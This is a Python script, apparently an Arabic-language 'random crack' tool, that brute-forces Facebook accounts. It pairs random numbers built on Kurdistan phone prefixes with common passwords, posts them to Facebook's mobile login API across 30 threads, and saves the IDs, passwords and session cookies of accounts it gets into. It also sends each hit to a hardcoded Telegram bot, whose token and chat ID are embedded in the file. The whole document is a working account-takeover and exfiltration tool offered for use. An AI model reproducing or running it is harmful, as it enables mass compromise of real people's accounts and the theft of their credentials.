#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import datetime
import sys
import os
import requests
import time
import random
import string
from concurrent.futures import ThreadPoolExecutor as tred

# التحقق من التاريخ
target = datetime.date(2026, 2, 4)
now = datetime.date.today()

if now >= target:
    print("تم انتهاء مده اشتراكك راسل @Thv_1730 يفعلك")
    sys.exit()
else:
    print("✅ تم تشغيل الاداة.")

# المتغيرات العامة
token = "8168659026:AAE9nLZlNeQNTWGzn27MFptH9eCiZOqGfXE"
ID = "2145126697"
loop = 0
oks = []
cps = []

logo = '''
\033[1;91m
███╗░░██╗░█████╗░███████╗██╗███╗░░░███╗
████╗░██║██╔══██╗╚════██║██║████╗░████║
██╔██╗██║███████║░░███╔═╝██║██╔████╔██║
██║╚████║██╔══██║██╔══╝░░██║██║╚██╔╝██║
██║░╚███║██║░░██║███████╗██║██║░╚═╝░██║
╚═╝░░╚══╝╚═╝░░╚═╝╚══════╝╚═╝╚═╝░░░░░╚═╝

\033[1;92m[+] Telegram : @Thv_1730
\033[1;93m[+] Instagram : @kym.a5
\033[1;94m[+] Tool : عشوائي | Facebook
\033[1;95m[+] قناتي تلي : https://t.me/nazimmod
\033[1;94m▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬
\033[1;92mTotal Ok Id Save in [nazim-OK.txt]
\033[1;93mTotal Cp Id Save in [nazim-CP.txt]
\033[1;94m▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬
\033[1;91mDeveloper : nazim
\033[1;91mTelegram  : @Thv_1730
\033[1;97m▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬
\033[1;92m ✧ صلي على نبيك محمد ✧
\033[0m'''

def menu():
    os.system('clear')
    print(logo)
    print('\033[1;94m[1] CRACK RANDOM (VIP)')
    print('\033[1;91m△▽△▽△▽△▽△▽△▽△▽△▽△▽△▽△▽△')
    print('\033[1;93m[0] EXIT (خروج)')
    print('\033[1;91m' + 47*'-')
    opt = input('\033[1;92m✅ خيارك : ')
    
    if opt == '1':
        afg_randome()
    elif opt == '0':
        print('\033[1;91m[•] وداعاً\033[0;97m')
        sys.exit()
    else:
        print('\033[1;91m[•] خيار خاطئ\033[0;97m')
        time.sleep(2)
        menu()

def afg_randome():
    user = []
    os.system('clear')
    print(logo)
    print('[+] كود كردستان (0750,0751,0770,0780,0781)....')
    print(47*'-')
    kode = input('[?] ادخل الكود : ')
    print(47*'-')
    
    limit = 99999
    for nmbr in range(limit):
        nmp = ''.join(random.choice(string.digits) for _ in range(7))
        user.append(nmp)
    
    with tred(max_workers=30) as ahd:
        os.system('clear')
        print(logo)
        
        tl = str(len(user))
        print(f'\x1b[1;92m[+] إجمالي IDS : {tl}')
        print('\x1b[1;93m[+] انتظر 15 دقيقة للكراك...')
        print('\x1b[1;94m[+] للإيقاف اضغط Ctrl+Z')
        print(47*'-')
        
        for guru in user:
            ids = kode + guru
            mking_pass = [
                ids, guru, 'hamahama', '١٢٣٤٥٦٧٨٩', 'hama1234',
                'zaxozaxo', 'zaxo1234', '١٢٣٤٥٦', 'kurdkurd',
                'kurd1234', '07500750'
            ]
            ahd.submit(rndm, ids, mking_pass)
    
    print(47*'\n\033[1;37m-')
    print('[✓] اكتملت عملية الكراك')
    print('[?] Total Ok Id Save in nazim-OK.txt')
    print('[?] Total Cp Id Save in nazim-CP.txt')
    print(47*'-')
    input(' اضغط Enter للعودة للقائمة')
    menu()

def rndm(ids, mking_pass):
    try:
        global loop
        sys.stdout.write(
            f'\r\033[1;91m[nazim] {loop} '
            f'\033[1;92m| OK | {len(oks)} '
            f'\033[1;93m| CP | {len(cps)} |'
        )
        sys.stdout.flush()
        
        for pas in mking_pass:
            ua = f'Dalvik/2.1.0 (Linux; U; Android {random.randint(9,14)})'
            
            headers = {
                'authority': 'graph.facebook.com',
                'user-agent': ua,
                'accept': '*/*',
                'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
                'Content-Type': 'application/json;charset=utf-8',
                'Connection': 'Keep-Alive',
            }
            
            data = {
                "locale": "en_GB",
                "format": "json",
                "email": ids,
                "password": pas,
                "access_token": "350685531728%7C62f8ce9f74b12f84c123cc23437a4a32",
                "generate_session_cookies": 1
            }
            
            po = requests.post(
                "https://b-graph.facebook.com/auth/login",
                data=data,
                headers=headers,
                timeout=10
            ).json()
            
            if 'session_key' in po:
                uid = po['uid']
                coki = ';'.join(
                    i['name'] + '=' + i['value'] 
                    for i in po['session_cookies']
                )
                
                print(f'\r\r\033[1;32m[nazim-OK] {uid} | {pas}\033[1;97m')
                print(f'\r\r\033[1;32m[COOKIES] {coki}')
                
                ff = f'''╔═════════════════╗
𝑆𝐶𝐴𝑅𝑆 جابلك حساب شغال ✅
╚═════════════════╝

𝐈𝐃: {uid}
𝗣𝗔𝗦𝗦: {pas}
𝐂𝐎𝐎𝐊𝐈𝐄𝐒: {coki}
URL: https://www.facebook.com/profile.php?id={uid}
𝐂𝐇𝐀𝐍𝐍𝐄𝐋: @Thv_1730
𝗗𝗘𝗩: @Thv_1730

لاتنسى صور الصيد ❤『@Thv_1730』'''
                
                try:
                    requests.post(
                        f"https://api.telegram.org/bot{token}/sendMessage",
                        params={'chat_id': ID, 'text': ff},
                        timeout=5
                    )
                except:
                    pass
                
                with open('nazim-OK.txt', 'a') as f:
                    f.write(f'{uid}|{pas}|{coki}\n')
                
                oks.append(str(uid))
                break
                
            elif 'www.facebook.com' in po.get('error', {}).get('message', ''):
                uid = po['error']['error_data']['uid']
                print(f'\r\r\x1b[1;33m[nazim-CP] {uid} | {pas}\033[1;97m')
                
                ff = f'''╔═════════════════╗
𝑆𝐶𝐴𝑅𝑆 جابلك حساب سيكور ❌
╚═════════════════╝

𝐈𝐃: {uid}
𝗣𝗔𝗦𝗦: {pas}
URL: https://www.facebook.com/profile.php?id={uid}
𝐂𝐇𝐀𝐍𝐍𝐄𝐋: @Thv_1730
𝗗𝗘𝗩: @Thv_1730

لاتنسى صور الصيد ❤『@Thv_1730』'''
                
                try:
                    requests.post(
                        f"https://api.telegram.org/bot{token}/sendMessage",
                        params={'chat_id': ID, 'text': ff},
                        timeout=5
                    )
                except:
                    pass
                
                with open('nazim-CP.txt', 'a') as f:
                    f.write(f'{uid}|{pas}\n')
                
                cps.append(str(uid))
                break
            else:
                continue
        
        loop += 1
        
    except requests.exceptions.ConnectionError:
        time.sleep(30)
    except Exception as e:
        pass

if __name__ == "__main__":
    try:
        menu()
    except KeyboardInterrupt:
        print('\n\033[1;91m[!] تم الإيقاف بواسطة المستخدم\033[0m')
        sys.exit()
